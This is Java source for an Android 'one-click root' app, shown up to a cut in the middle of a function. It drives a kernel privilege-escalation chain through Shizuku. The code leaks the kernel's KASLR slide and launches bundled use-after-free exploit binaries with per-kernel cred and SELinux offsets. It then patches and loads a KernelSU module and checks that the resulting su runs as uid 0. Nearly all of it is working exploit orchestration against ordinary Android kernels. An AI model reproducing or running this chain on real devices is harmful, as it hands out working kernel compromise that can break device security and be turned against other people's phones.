package com.aiden.honoroneclick;

import android.content.Intent;
import android.content.pm.PackageInfo;
import android.content.pm.PackageManager;
import android.graphics.Color;
import android.net.Uri;
import android.os.Bundle;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.os.ParcelFileDescriptor;
import android.os.PowerManager;
import android.util.Log;
import android.view.HapticFeedbackConstants;
import android.view.Window;
import android.view.WindowManager;
import android.widget.Toast;

import androidx.activity.ComponentActivity;
import androidx.compose.ui.platform.ComposeView;
import androidx.core.content.FileProvider;
import androidx.core.view.WindowCompat;

import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.io.OutputStream;
import java.nio.ByteBuffer;
import java.nio.ByteOrder;
import java.nio.charset.StandardCharsets;
import java.security.MessageDigest;
import java.util.HashMap;
import java.util.Map;
import java.util.concurrent.TimeUnit;

import org.json.JSONArray;
import org.json.JSONObject;

import moe.shizuku.server.IRemoteProcess;
import moe.shizuku.server.IShizukuService;
import rikka.shizuku.Shizuku;
import rikka.shizuku.ShizukuBinderWrapper;

public final class MainActivity extends ComponentActivity implements UiActions {
    private static final int REQ_SHIZUKU = 1001;
    private static volatile String WORK;
    private static final String CVE_98260_ROOT_SOCKET_PREFIX =
            "/data/local/tmp/cve98260-root-";
    private static final long CVE_98260_QUIET_WAIT_MS = 15_000L;
    private static final long CVE_98260_POLL_INTERVAL_MS = 15_000L;
    private static final long CVE_98260_ROOT_TIMEOUT_MS = 5 * 60_000L;
    private static final String MANAGER = BuildConfig.ROOT_MANAGER_PACKAGE;
    private static final long MANAGER_VERSION_CODE = BuildConfig.ROOT_MANAGER_VERSION_CODE;
    private static final String MANAGER_CERT_SHA256 = BuildConfig.ROOT_MANAGER_CERT_SHA256;
    private static final String MANAGER_ASSET_SHA256 = BuildConfig.ROOT_MANAGER_ASSET_SHA256;
    private static final String MANAGER_ASSET_NAME = BuildConfig.ROOT_MANAGER_ASSET_NAME;
    private static final String MANAGER_NAME = BuildConfig.ROOT_MANAGER_NAME;
    private static final String SHIZUKU_ASSET_SHA256 =
            "6e273ab0e991c4e79bc8b1bbb9b9dd739ccac1a8712a541a214078886b7b790f";

    private static final class KernelProfile {
        final String id;
        final String kernel;
        final long timerLink;
        final long credLink;
        final long slideSiteLow;
        final long selinuxLink;
        final long userNs;
        final long rootUser;
        final long groups;
        final long ucounts;
        final int kitimerSize;
        final int kitimerNode;
        final int taskCred;
        final int credSize;
        final int taskSize;
        final int slabObjects;
        final int slabPages;
        final String moduleAsset;
        final String symbolsAsset;

        KernelProfile(String id, String kernel, long timerLink, long credLink,
                      long slideSiteLow, long selinuxLink, long userNs,
                      long rootUser, long groups, long ucounts,
                      int kitimerSize, int kitimerNode,
                      int taskCred, int credSize, int taskSize,
                      int slabObjects, int slabPages,
                      String moduleAsset, String symbolsAsset) {
            this.id = id;
            this.kernel = kernel;
            this.timerLink = timerLink;
            this.credLink = credLink;
            this.slideSiteLow = slideSiteLow;
            this.selinuxLink = selinuxLink;
            this.userNs = userNs;
            this.rootUser = rootUser;
            this.groups = groups;
            this.ucounts = ucounts;
            this.kitimerSize = kitimerSize;
            this.kitimerNode = kitimerNode;
            this.taskCred = taskCred;
            this.credSize = credSize;
            this.taskSize = taskSize;
            this.slabObjects = slabObjects;
            this.slabPages = slabPages;
            this.moduleAsset = moduleAsset;
            this.symbolsAsset = symbolsAsset;
        }
    }

    private final Handler ui = new Handler(Looper.getMainLooper());
    private final Shizuku.OnBinderReceivedListener binderReceivedListener = this::refreshShizuku;
    private final Shizuku.OnBinderDeadListener binderDeadListener = this::refreshShizuku;
    private final Shizuku.OnRequestPermissionResultListener permissionResultListener =
            (request, result) -> refreshShizuku();
    private PowerManager.WakeLock wakeLock;
    private UiState uiState;
    private int progressValue = 4;
    private volatile boolean busy;
    private volatile String cve98260RootSocket;

    @Override
    protected void onCreate(Bundle state) {
        super.onCreate(state);
        wakeLock = ((PowerManager) getSystemService(POWER_SERVICE))
                .newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "HonorOneClick:run");
        wakeLock.setReferenceCounted(false);
        Window window = getWindow();
        window.setStatusBarColor(Color.TRANSPARENT);
        window.setNavigationBarColor(Color.TRANSPARENT);
        WindowCompat.setDecorFitsSystemWindows(window, false);
        uiState = new UiState();
        refreshManagerStatus();
        ComposeView composeView = new ComposeView(this);
        ComposeBridge.attach(composeView, uiState, this);
        setContentView(composeView);
        Shizuku.addBinderReceivedListenerSticky(binderReceivedListener);
        Shizuku.addBinderDeadListener(binderDeadListener);
        Shizuku.addRequestPermissionResultListener(permissionResultListener);
        refreshShizuku();
    }

    @Override
    protected void onResume() {
        super.onResume();
        refreshManagerStatus();
        refreshShizuku();
    }

    @Override
    protected void onDestroy() {
        Shizuku.removeBinderReceivedListener(binderReceivedListener);
        Shizuku.removeBinderDeadListener(binderDeadListener);
        Shizuku.removeRequestPermissionResultListener(permissionResultListener);
        if (wakeLock != null && wakeLock.isHeld()) {
            wakeLock.release();
        }
        super.onDestroy();
    }

    private void refreshManagerStatus() {
        boolean installed = isOfficialManagerInstalled();
        ui.post(() -> {
            if (busy || uiState.getRootReady()) {
                uiState.setManagerInstalled(installed);
                return;
            }
            if (installed) {
                uiState.updateManager("Installed", true, StatusTone.READY);
            } else {
                uiState.updateManager("Not Installed", false, StatusTone.WARNING);
            }
        });
    }

    private void refreshShizuku() {
        try {
            boolean ping = Shizuku.pingBinder();
            boolean permission = ping && Shizuku.checkSelfPermission()
                    == android.content.pm.PackageManager.PERMISSION_GRANTED;
            if (permission) {
                ui.post(() -> {
                    uiState.updateShizuku("Authorized", true, StatusTone.READY);
                    if (!busy && !uiState.getRootReady()) {
                        uiState.setStatus("Shizuku Ready",
                                "Public AIDL channel is available; ready to start privilege escalation",
                                StatusTone.READY, true);
                    }
                });
                new Thread(this::refreshKernelProfile, "honor-kernel-profile").start();
            } else if (ping) {
                ui.post(() -> {
                    uiState.updateShizuku("Pending Auth", false, StatusTone.WARNING);
                    if (!busy && !uiState.getRootReady()) {
                        uiState.setStatus("Waiting for Authorization",
                                "Shizuku service detected; tap 01 to grant permission to this app",
                                StatusTone.WARNING, false);
                    }
                });
            } else {
                ui.post(() -> {
                    uiState.updateShizuku("Disconnected", false, StatusTone.WARNING);
                    if (!busy && !uiState.getRootReady()) {
                        uiState.setStatus("Shizuku Not Running",
                                "Start the official Shizuku service via Wireless Debugging first",
                                StatusTone.WARNING, false);
                    }
                });
            }
        } catch (Throwable t) {
            ui.post(() -> {
                uiState.updateShizuku("Error", false, StatusTone.ERROR);
                if (!busy && !uiState.getRootReady()) {
                    uiState.setStatus("Shizuku Disconnected",
                            "Unable to read Shizuku binder",
                            StatusTone.ERROR, false);
                }
            });
        }
    }

    private void requestShizuku() {
        try {
            if (!Shizuku.pingBinder()) {
                openShizukuInstaller();
                return;
            }
            if (Shizuku.checkSelfPermission() !=
                    android.content.pm.PackageManager.PERMISSION_GRANTED) {
                Shizuku.requestPermission(REQ_SHIZUKU);
                log("Shizuku permission requested; please allow it on the system authorization page.");
            } else {
                refreshShizuku();
                log("Shizuku permission is ready.");
            }
        } catch (Throwable t) {
            logError("Shizuku request failed: " + t);
        }
    }

    private void openManagerInstaller() {
        try {
            if (isOfficialManagerInstalled()) {
                log("Detected official:  " + MANAGER_NAME + " manager, signature and version verified.");
                launchPackage(MANAGER);
                return;
            }
            throw new IllegalStateException("Installed " + MANAGER_NAME + " manager signature or version mismatch");
        } catch (Exception missing) {
            try {
                installBundledApk(MANAGER_ASSET_NAME);
            } catch (Throwable t) {
                logError("manager signature or version mismatch" + t);
            }
        }
    }

    @Override
    public void onConnectShizuku() {
        requestShizuku();
    }

    @Override
    public void onOpenKernelSu() {
        openManagerInstaller();
    }

    @Override
    public void onStartRoot() {
        getWindow().getDecorView().performHapticFeedback(
                HapticFeedbackConstants.CONFIRM);
        startPipeline();
    }

    @Override
    public void onSelectExploit(ExploitChoice choice) {
        uiState.setExploitChoice(choice);
        log("Selected exploit chain: " + choice.getLabel());
    }

    private void refreshKernelProfile() {
        try {
            if (!Shizuku.pingBinder() || Shizuku.checkSelfPermission()
                    != android.content.pm.PackageManager.PERMISSION_GRANTED)
                return;
            String kernel = probe("uname -r").trim();
            if (kernel.isEmpty())
                return;
            ui.post(() -> uiState.updateKernel(kernel));
        } catch (Throwable ignored) {
        }
    }

    @Override
    public void onClearLogs() {
        uiState.clearLogs();
    }

    private void installBundledApk(String assetName) throws Exception {
        boolean shizuku = "ShizukuManager.apk".equals(assetName);
        byte[] expected = hexToBytes(shizuku
                ? SHIZUKU_ASSET_SHA256 : MANAGER_ASSET_SHA256);
        MessageDigest digest = MessageDigest.getInstance("SHA-256");
        File directory = new File(getCacheDir(), "installer");
        if (!directory.exists() && !directory.mkdirs())
            throw new IllegalStateException("Unable to create installer cache directory");
        File apk = new File(directory,
                shizuku ? "ShizukuManager.apk" : MANAGER_ASSET_NAME);
        try (InputStream in = getAssets().open(assetName);
             OutputStream out = new FileOutputStream(apk)) {
            byte[] b = new byte[65536];
            int n;
            while ((n = in.read(b)) > 0) {
                out.write(b, 0, n);
                digest.update(b, 0, n);
            }
            out.flush();
        }
        if (!MessageDigest.isEqual(expected, digest.digest())) {
            apk.delete();
            throw new IllegalStateException((shizuku ? "Shizuku" : MANAGER_NAME)
                    + " installer package verification failed");
        }
        Uri uri = FileProvider.getUriForFile(
                this, getPackageName() + ".fileprovider", apk);
        Intent prompt = new Intent(Intent.ACTION_VIEW)
                .setDataAndType(uri, "application/vnd.android.package-archive")
                .addFlags(Intent.FLAG_GRANT_READ_URI_PERMISSION
                        | Intent.FLAG_ACTIVITY_NEW_TASK);
        startActivity(prompt);
        log("System installer opened, please confirm installing official "
                + (shizuku ? "Shizuku" : MANAGER_NAME) + ".");
    }

    private boolean isOfficialManagerInstalled() {
        try {
            PackageInfo info = getPackageManager().getPackageInfo(
                    MANAGER, PackageManager.GET_SIGNING_CERTIFICATES);
            if (info.getLongVersionCode() != MANAGER_VERSION_CODE
                    || info.signingInfo == null
                    || info.signingInfo.getApkContentsSigners() == null
                    || info.signingInfo.getApkContentsSigners().length == 0)
                return false;
            byte[] cert = info.signingInfo.getApkContentsSigners()[0].toByteArray();
            String actual = toHex(MessageDigest.getInstance("SHA-256").digest(cert));
            return MANAGER_CERT_SHA256.equals(actual);
        } catch (Throwable ignored) {
            return false;
        }
    }

    private void openShizukuInstaller() {
        try {
            getPackageManager().getPackageInfo("moe.shizuku.privileged.api", 0);
            launchPackage("moe.shizuku.privileged.api");
            log("Opened Shizuku. Please start the service inside Shizuku, then return to authorize this app.");
        } catch (Exception missing) {
            try {
                installBundledApk("ShizukuManager.apk");
            } catch (Throwable t) {
                logError("Failed to launch Shizuku: " + t);
            }
        }
    }

    private void startPipeline() {
        if (busy) return;
        busy = true;
        progress(6);
        uiState.clearLogs();
        uiState.resetStages();
        uiState.setRootReady(false);
        uiState.setBusy(true);
        uiState.setStatus("Verifying environment", "Checking device, kernel, and Shizuku status",
                StatusTone.RUNNING, false);
        setKernelState("Checking", StatusTone.RUNNING);
        getWindow().addFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON);
        log("Starting execution. The full process may take 10-30 minutes; the screen will stay on.");
        wakeLock.acquire(30 * 60 * 1000L);
        new Thread(this::pipeline, "honor-oneclick").start();
    }

    private String probe(String command) {
        try {
            Process p = shellProcess(command);
            try (OutputStream ignored = p.getOutputStream()) {
            }
            String out = readAll(p.getInputStream());
            String err = readAll(p.getErrorStream());
            p.waitFor();
            return out + err;
        } catch (Throwable t) {
            return "";
        }
    }

    private void pipeline() {
        try {
            if (!Shizuku.pingBinder())
                throw new IllegalStateException("Shizuku is not running, please start the service first");
            if (Shizuku.checkSelfPermission() !=
                    android.content.pm.PackageManager.PERMISSION_GRANTED)
                throw new IllegalStateException("Shizuku permission not granted");
            stage("Checking device", 14);
            String kernel = shell("uname -r").trim();
            String model = shell("getprop ro.product.model").trim();
            String device = shell("getprop ro.product.device").trim();
            ui.post(() -> uiState.updateKernel(kernel));
            log("model=" + model + " device=" + device + " kernel=" + kernel);
            log("Actual kernel: " + kernel + "; auto route: "
                    + SupportedKernels.recommendedFor(kernel).getLabel());

            ExploitChoice requested = uiState.getExploitChoice();
            ExploitChoice route = resolveExploit(kernel, requested);
            log("Final exploit chain: " + route.getLabel());

            setSystemStatus("Preparing root", "Selected " + route.getLabel() + " exploit chain",
                    StatusTone.RUNNING, false);
            stage("Preparing common components", 24);
            prepareWorkDirectory();
            stageCommonAssets();

            stage("Checking existing " + MANAGER_NAME, 34);
            boolean moduleLive = shell(
                    "grep -qi kernelsu /proc/modules && echo LIVE || echo OFF").contains("LIVE");
            setKernelState(moduleLive ? "Module Loaded" : "Module Not Loaded",
                    moduleLive ? StatusTone.READY : StatusTone.IDLE);
            String existingUid = moduleLive
                    ? shell("timeout 15 /system/bin/su -c 'id -u' 2>/dev/null || true").trim()
                    : "";
            log("module=" + (moduleLive ? "Live" : "Not Loaded")
                    + " existing su uid=" + emptyAsUnknown(existingUid));
            if (moduleLive && !"0".equals(existingUid))
                setKernelState("Needs Init", StatusTone.WARNING);
            if (moduleLive) {
                stage("Reusing existing " + MANAGER_NAME, 72);
                setSystemStatus("Taking over " + MANAGER_NAME, "Reusing module loaded in this boot",
                        StatusTone.RUNNING, false);
                String grant = initializeKernelSU();
                log(grant.trim());
                finishRoot(route, true);
                return;
            }

            if (route == ExploitChoice.CVE_98260) {
                runCve98260Pipeline(kernel);
            } else if (route == ExploitChoice.CVE_99491) {
                runCve99491Pipeline(kernel);
            } else {
                runCve98260Pipeline(kernel);
            }
            finishRoot(route, false);
        } catch (Throwable t) {
            setKernelState("Not Ready", StatusTone.ERROR);
            ui.post(() -> uiState.failCurrentStage());
            ui.post(() -> {
                uiState.setStatus("Root incomplete",
                        "Check logs; if 98260 memory reclamation has started, do not retry immediately, reboot device first",
                        StatusTone.ERROR, false);
            });
            logError("✗ " + t);
        } finally {
            busy = false;
            ui.post(() -> {
                uiState.setBusy(false);
                getWindow().clearFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON);
                if (wakeLock != null && wakeLock.isHeld()) {
                    wakeLock.release();
                }
            });
        }
    }

    private static boolean isKnownCve98260Kernel(String kernel) {
        return SupportedKernels.supports98260(kernel);
    }

    private static boolean isCve99491Kernel(String kernel) {
        return SupportedKernels.supports99491(kernel);
    }

    private ExploitChoice resolveExploit(String kernel, ExploitChoice requested) {
        if (requested == ExploitChoice.CVE_99491)
            return ExploitChoice.CVE_99491;
        if (requested == ExploitChoice.CVE_98260)
            return ExploitChoice.CVE_98260;
        if (isCve99491Kernel(kernel))
            return ExploitChoice.CVE_99491;
        if (isKnownCve98260Kernel(kernel))
            return ExploitChoice.CVE_98260;
        return ExploitChoice.CVE_98260;
    }

    private void stageCommonAssets() throws Exception {
        stageAsset("ksu_grant", WORK + "/ksu_grant", "755");
        stageAsset("ksu_grant.sh", WORK + "/ksu_grant.sh", "755");
        stageAsset("root_stage.sh", WORK + "/root_stage.sh", "755");
        stageAsset("ksud", WORK + "/ksud", "755");
    }

    private KernelProfile findKernelProfile(String kernel) throws Exception {
        JSONObject root = new JSONObject(new String(
                readAsset("exploit-profiles.json"), StandardCharsets.UTF_8));
        JSONArray profiles = root.getJSONArray("profiles");
        for (int i = 0; i < profiles.length(); i++) {
            JSONObject p = profiles.getJSONObject(i);
            if (!kernel.equals(p.getString("kernel"))) continue;
            if (p.has("vulnerable") && !p.getBoolean("vulnerable"))
                throw new IllegalStateException("Kernel profile failed exploit path check:" + kernel);
            return profileFromJson(p);
        }
        throw new IllegalStateException(
                "No matching 98260 profile for actual kernel: " + kernel);
    }

    private KernelProfile profileFromJson(JSONObject p) throws Exception {
        return new KernelProfile(
                p.getString("id"),
                p.getString("kernel"),
                Long.parseUnsignedLong(p.getString("timer_link")
                        .replaceFirst("^0x", ""), 16),
                Long.parseUnsignedLong(p.getString("cred_link")
                        .replaceFirst("^0x", ""), 16),
                Long.parseUnsignedLong(p.getString("slide_site_low")
                        .replaceFirst("^0x", ""), 16),
                Long.parseUnsignedLong(p.getString("selinux_link")
                        .replaceFirst("^0x", ""), 16),
                Long.parseUnsignedLong(p.getString("user_ns")
                        .replaceFirst("^0x", ""), 16),
                Long.parseUnsignedLong(p.getString("root_user")
                        .replaceFirst("^0x", ""), 16),
                Long.parseUnsignedLong(p.getString("groups")
                        .replaceFirst("^0x", ""), 16),
                Long.parseUnsignedLong(p.getString("ucounts")
                        .replaceFirst("^0x", ""), 16),
                p.getInt("kitimer_size"),
                p.getInt("kitimer_node"),
                p.getInt("task_cred"),
                p.getInt("cred_size"),
                p.optInt("task_size", 0),
                p.getInt("slab_objects"),
                p.getInt("slab_pages"),
                p.getString("module_asset"),
                p.getString("symbols_asset"));
    }

    private void runCve98260Pipeline(String kernel) throws Exception {
        KernelProfile profile = findKernelProfile(kernel);
        log("98260 kernel profile: " + profile.id + " · " + kernel);
        stage("Preparing CVE-2026-98260 components");
        for (String name : new String[]{"cve98260_plant", "cve98260_slide",
                "cve98260_su", "cve98260_module"}) {
            stageAsset(name, WORK + "/" + name, "755");
        }

        String activeSocket = findReusableCve98260RootSocket();
        boolean reuseRoot = activeSocket != null;
        cve98260RootSocket = reuseRoot
                ? activeSocket
                : CVE_98260_ROOT_SOCKET_PREFIX
                        + Long.toHexString(System.nanoTime()) + ".sock";
        if (reuseRoot) {
            log("Found existing 98260 root channel from this boot, reusing directly: " + cve98260RootSocket);
        } else {
            log("98260 socket=" + cve98260RootSocket);
            String parked = probe("pidof cve98260_plant 2>/dev/null").trim();
            if (!parked.isEmpty())
                throw new IllegalStateException(
                        "Detected existing 98260 process (pid " + parked + "）but root channel is unavailable; please reboot device, do not relaunch");
            log("98260 CLI equivalent path: skipping pre-check, waiting silently after launch.");
        }

        stage("Fetching 98260 KASLR");
        String probeOut = shell("cd " + WORK + " && ./cve98260_slide"
                + " --site-low " + hex(profile.slideSiteLow));
        long slide = parseCve98260Slide(probeOut, profile.timerLink);
        log("98260 slide=" + hex(slide));

        if (!reuseRoot) {
            stage("Starting CVE-2026-98260");
            setSystemStatus("Acquiring Root", "98260 is reclaiming timer slab, may take several minutes", false);
            String start = shell("cd " + WORK
                    + " && if ! rm -f cve98260.log '" + cve98260RootSocket
                    + "'"
                    + "; then echo ROOT_SOCKET_CLEAN_FAILED; exit 1; fi"
                    + " && (PC98260_SOCK='" + cve98260RootSocket
                    + "' /system/bin/setsid ./cve98260_plant --slide " + hex(slide)
                    + " --timer-link " + hex(profile.timerLink)
                    + " --cred-link " + hex(profile.credLink)
                                        + " --selinux-link " + hex(profile.selinuxLink)
                    + " --user-ns " + hex(profile.userNs)
                    + " --root-user " + hex(profile.rootUser)
                    + " --groups " + hex(profile.groups)
                    + " --ucounts " + hex(profile.ucounts)
                    + " --kitimer-size " + profile.kitimerSize
                    + " --kitimer-node " + profile.kitimerNode
                    + (profile.taskSize > 0
                            ? " --task-size " + profile.taskSize : "")
                    + " --task-cred " + profile.taskCred
                    + " --cred-size " + profile.credSize
                    + " --slab-objects " + profile.slabObjects
                    + " --slab-pages " + profile.slabPages
                    + " --padding-timers 4096"
                    + " > cve98260.log 2>&1 < /dev/null & echo STARTED)");
            log(start.trim());
            if (start.contains("ROOT_SOCKET_CLEAN_FAILED")
                    || !start.contains("STARTED"))
                throw new IllegalStateException(
                        "98260 start failed: leftover root socket could not be cleaned, please reboot device and retry");
            waitForCve98260Root();
        }

        stage("Generating " + MANAGER_NAME + " module");
        byte[] template = readAsset(profile.moduleAsset);
        Map<String, Long> symbols = loadSymbols(profile.symbolsAsset);
        byte[] module = patchModule(template, symbols, slide);
        stageBytes("ksu-patched.ko", module, "644");

        stage("Loading " + MANAGER_NAME + " module");
        boolean moduleLive = shell(
                "grep -qi kernelsu /proc/modules && echo LIVE || echo OFF")
                .contains("LIVE");
        if (!moduleLive) {
            String load = shell(cve98260SuCommand("-c '"
                    + WORK + "/cve98260_module " + WORK + "/ksu-patched.ko'"));
            log(load.trim());
        } else {
            log(MANAGER_NAME + " module is already loaded, skipping finit_module.");
        }
        if (!waitForKernelSuModule())
            throw new IllegalStateException(MANAGER_NAME + " module load failed");
        setKernelState("Module Loaded", StatusTone.READY);

        // KernelSU restores SELinux to Enforcing. Subsequent bootstrap socket
        // may no longer be connectable by shell, so cleanup must only use KernelSU's su channel.
        stage("Initializing " + MANAGER_NAME + " userspace");
        String grant = initializeKernelSU();
        log(grant.trim());
    }

    private long parseCve98260Slide(String text, long timerLink) {
        long found = 0;
        for (String line : text.split("\\r?\\n")) {
            int at = line.indexOf("site=");
            if (at < 0) continue;
            String token = line.substring(at + 5).split("\\s+")[0];
            try {
                long site = Long.parseUnsignedLong(
                        token.replaceFirst("^0x", ""), 16);
                long slide = site - timerLink;
                if (slide > 0 && (slide & 0xfffL) == 0) {
                    found = slide;
                    log("slide leak: " + line.trim());
                }
            } catch (NumberFormatException ignored) {
            }
        }
        if (found == 0)
            throw new IllegalStateException("98260 KASLR probe did not obtain a valid site");
        return found;
    }

    private boolean waitForKernelSuModule() throws Exception {
        for (int i = 0; i < 20; i++) {
            if (shell("grep -qi kernelsu /proc/modules && echo LIVE || echo OFF")
                    .contains("LIVE"))
                return true;
            Thread.sleep(500);
        }
        return false;
    }

    private String findReusableCve98260RootSocket() throws Exception {
        String sockets = probe("cat /proc/net/unix 2>/dev/null | tr ' ' '\\n'"
                + " | grep '^" + CVE_98260_ROOT_SOCKET_PREFIX
                + "' | sort -u").trim();
        if (sockets.isEmpty())
            return null;
        for (String path : sockets.split("\\r?\\n")) {
            if (!isSafeCve98260SocketPath(path)) continue;
            String uid = probe("PC98260_SOCK='" + path + "' "
                    + WORK + "/cve98260_su -c 'id -u' 2>/dev/null").trim();
            if ("0".equals(uid))
                return path;
        }
        throw new IllegalStateException(
                "Active 98260 rootd detected, but the root channel is unavailable; please reboot the device and try again");
    }

    private String cve98260SuCommand(String arguments) {
        return "PC98260_SOCK='" + cve98260RootSocket + "' "
                + WORK + "/cve98260_su " + arguments;
    }

    private static boolean isSafeCve98260SocketPath(String path) {
        return path != null
                && path.length() < 108
                && path.matches("^/data/local/tmp/cve98260-root[-A-Za-z0-9_.]*\\.sock$");
    }

    private void waitForCve98260Root() throws Exception {
        log("98260 started; waiting quietly for " + TimeUnit.MILLISECONDS.toSeconds(
                CVE_98260_QUIET_WAIT_MS) + " seconds before verifying.");
        Thread.sleep(CVE_98260_QUIET_WAIT_MS);

        long deadline = System.currentTimeMillis() + CVE_98260_ROOT_TIMEOUT_MS;
        while (System.currentTimeMillis() < deadline) {
            String snapshot = probe(
                    "echo __H1_ID__; "
                            + cve98260SuCommand("-c 'id' 2>/dev/null")
                            + "; echo __H1_LOG__; tail -n 80 " + WORK
                            + "/cve98260.log 2>/dev/null; echo __H1_PID__; "
                            + "pidof cve98260_plant 2>/dev/null");
            int idAt = snapshot.indexOf("__H1_ID__");
            int logAt = snapshot.indexOf("__H1_LOG__");
            int pidAt = snapshot.indexOf("__H1_PID__");
            String id = idAt >= 0
                    ? snapshot.substring(idAt + "__H1_ID__".length(),
                            logAt >= 0 ? logAt : snapshot.length()).trim()
                    : snapshot.trim();
            String tail = logAt >= 0
                    ? snapshot.substring(logAt + "__H1_LOG__".length(),
                            pidAt >= 0 ? pidAt : snapshot.length()).trim()
                    : "";
            String running = pidAt >= 0
                    ? snapshot.substring(pidAt + "__H1_PID__".length()).trim()
                    : "";

            if (id.contains("uid=0")) {
                log("98260 root channel ready: " + id.replace("\n", " | "));
                return;
            }
            if (tail.contains("unsafe state; holding process")
                    || tail.contains("leak failed")) {
                logImportantLines(tail, "");
                throw new IllegalStateException(
                        "98260 reclaim failed in this round and UAF process is parked; please reboot the device and try again");
            }
            if (running.isEmpty() && tail.isEmpty())
                throw new IllegalStateException(
                        "98260 process did not start and has no logs; please reboot the device and try again");

            logImportantLines(tail, "");
            progress(Math.min(78, progressValue + 1));
            Thread.sleep(CVE_98260_POLL_INTERVAL_MS);
        }
        throw new IllegalStateException("98260 timed out waiting for root; please reboot the device and run again");
    }

    private void logImportantLines(String text, String prefix) {
        int shown = 0;
        for (String line : text.split("\\r?\\n")) {
            String trimmed = line.trim();
            if (trimmed.isEmpty()) continue;
            if (!prefix.isEmpty() && !trimmed.contains(prefix)) continue;
            log("  " + (trimmed.length() > 220 ? trimmed.substring(0, 220) + "…" : trimmed));
            if (++shown >= 12) return;
        }
    }

    private void finishRoot(ExploitChoice route, boolean reused) {
        cleanupStagingAfterSuccess();
        setKernelState("Running", StatusTone.SUCCESS);
        stage("Done", 100);
        ui.post(() -> uiState.completeCurrentStage());
        progress(100);
        showRootReady();
        log(reused
                ? "🎉 root ready; reused existing " + MANAGER_NAME + "."
                : "🎉 root succeeded; exploit " + route.getLabel()
                        + "，" + MANAGER_NAME + " manager is ready to manage permissions and modules.");
        launchPackage(MANAGER);
    }

    private void cleanupStagingAfterSuccess() {
        String work = WORK;
        StringBuilder cmd = new StringBuilder(
                "rm -f /data/local/tmp/exp117 /data/local/tmp/ko_patch"
                        + " /data/local/tmp/ko_syms-117.txt /data/local/tmp/ksu-template-117.ko"
                        + " /data/local/tmp/ksu-patched.ko /data/local/tmp/ksud"
                        + " /data/local/tmp/root_stage.sh");
        if (work != null && work.matches("^/data/local/tmp/honor-run-[0-9a-fA-F]+$")) {
            cmd.append(" && rm -rf '").append(work).append("'");
        }
        String rmCmd = cmd.toString();
        try {
            String out = probe("timeout 15 /system/bin/su -c \"" + rmCmd
                    + "\" 2>/dev/null || (" + rmCmd + ")").trim();
            if (!out.isEmpty()) {
                log("Cleanup note: " + out);
            }
            log("Cleaned up temporary directory and staging files.");
        } catch (Throwable t) {
            log("Failed to clean up temporary files (does not affect Root): " + t);
        }
    }

    private String initializeKernelSU() throws Exception {
            shell("cp " + WORK + "/root_stage.sh /data/local/tmp/root_stage.sh"
                    + " && chmod 755 /data/local/tmp/root_stage.sh");
            String grant = shell("cd " + WORK + " && ./ksu_grant");
            if (!grant.contains("grant_root_rc=0") || !grant.contains("ROOT_STAGE_OK"))
                throw new IllegalStateException(MANAGER_NAME + " root fd initialization failed");
            String rootIdentity = shell("cat " + WORK + "/root_id").trim();
            log("root identity: " + rootIdentity.replace("\n", " | "));
            if (!rootIdentity.contains("uid=0(root)") || !rootIdentity.contains("context=u:r:ksu:s0"))
                throw new IllegalStateException(MANAGER_NAME + " root identity verification failed");
            // Check from a fresh shell without env/timeout, which bypass
            // mksh's access() preflight and can hide broken cached credentials.
            String directSu = shell("/system/bin/su -c id").trim();
            log("direct su identity: " + directSu.replace("\n", " | "));
            if (!directSu.contains("uid=0(root)") || !directSu.contains("context=u:r:ksu:s0"))
                throw new IllegalStateException(
                        "Normal shell su verification failed; please reboot the device and re-escalate to avoid reusing old " + MANAGER_NAME + " module");
            return grant;
    }

    private Map<String, Long> loadSymbols(String assetName) throws Exception {
        return parseSymbolMap(readAsset(assetName));
    }

    static Map<String, Long> parseSymbolMap(byte[] data) {
        Map<String, Long> map = new HashMap<>(180000);
        for (String line : new String(data, StandardCharsets.UTF_8).split("\n")) {
            String s = line.trim();
            String[] parts = s.split("\\s+", 3);
            if (parts.length < 2) continue;
            try {
                long value = Long.parseUnsignedLong(parts[0], 16);
                String name;
                if (parts.length == 3 && parts[1].length() == 1
                        && Character.isLetter(parts[1].charAt(0))) {
                    name = parts[2];
                } else {
                    int sp = s.indexOf(' ');
                    name = s.substring(sp + 1).trim();
                }
                map.put(name, value);
            } catch (NumberFormatException ignored) {}
        }
        return map;
    }

    private static byte[] patchModule(byte[] raw, Map<String, Long> symbols, long slide) {
        ByteBuffer b = ByteBuffer.wrap(raw).order(ByteOrder.LITTLE_ENDIAN);
        long shoff = b.getLong(0x28);
        int shentsize = b.getShort(0x3a) & 0xffff;
        int shnum = b.getShort(0x3c) & 0xffff;
        int shstr = b.getShort(0x3e) & 0xffff;
        int symSec = -1, modInfoSec = -1;
        for (int i = 0; i < shnum; i++) {
            int p = (int)(shoff + (long) i * shentsize);
            int type = b.getInt(p + 4);
            if (type == 2) symSec = i;
        }
        if (symSec < 0) throw new IllegalStateException("module has no symtab");
        int shstrHdr = (int)(shoff + (long) shstr * shentsize);
        int shstrOff = (int)b.getLong(shstrHdr + 24);
        int shstrSize = (int)b.getLong(shstrHdr + 32);
        for (int i = 0; i < shnum; i++) {
            int p = (int)(shoff + (long) i * shentsize);
            int nameOff = b.getInt(p);
            if (nameOff <= 0 || nameOff >= shstrSize) continue;
            int end = shstrOff + nameOff;
            while (end < shstrOff + shstrSize && raw[end] != 0) end++;
            String name = new String(raw, shstrOff + nameOff,
                    end - shstrOff - nameOff, StandardCharsets.UTF_8);
            if (".modinfo".equals(name)) modInfoSec = i;
        }
        int symHdr = (int)(shoff + (long) symSec * shentsize);
        int symOff = (int)b.getLong(symHdr + 24);
        int symSize = (int)b.getLong(symHdr + 32);
        int link = b.getInt(symHdr + 40);
        int strHdr = (int)(shoff + (long) link * shentsize);
        int strOff = (int)b.getLong(strHdr + 24);
        int strSize = (int)b.getLong(strHdr + 32);
        int patched = 0;
        int repaired = 0;
        int undefined = 0;
        for (int p = symOff; p + 24 <= symOff + symSize; p += 24) {
            int nameOff = b.getInt(p);
            int shndx = b.getShort(p + 6) & 0xffff;
            if (shndx == 0xffff)  {
                if (modInfoSec < 0) throw new IllegalStateException(
                        "module has corrupted section index but no .modinfo");
                b.putShort(p + 6, (short)modInfoSec);
                repaired++;
                continue;
            }
            if (nameOff <= 0 || nameOff >= strSize) continue;
            int end = strOff + nameOff;
            while (end < strOff + strSize && raw[end] != 0) end++;
